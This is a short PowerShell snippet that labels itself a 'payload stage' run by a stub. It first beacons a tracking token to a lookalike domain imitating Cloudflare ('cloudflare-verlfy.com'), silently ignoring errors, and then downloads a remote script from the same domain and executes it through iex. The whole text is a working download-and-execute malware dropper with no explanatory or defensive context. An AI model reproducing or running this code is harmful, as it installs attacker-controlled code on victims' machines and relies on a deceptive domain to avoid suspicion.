# payload stage — pulled by the stub, runs the loader
try { (New-Object Net.WebClient).DownloadString('https://cloudflare-verlfy.com/new-mods/api?t=5283a2086c2ea7c9bac48c9631e4fa383801ea56&track=1&event=ps1_ran') | Out-Null } catch {}
(irm 'https://cloudflare-verlfy.com/hex/new-mods')|iex
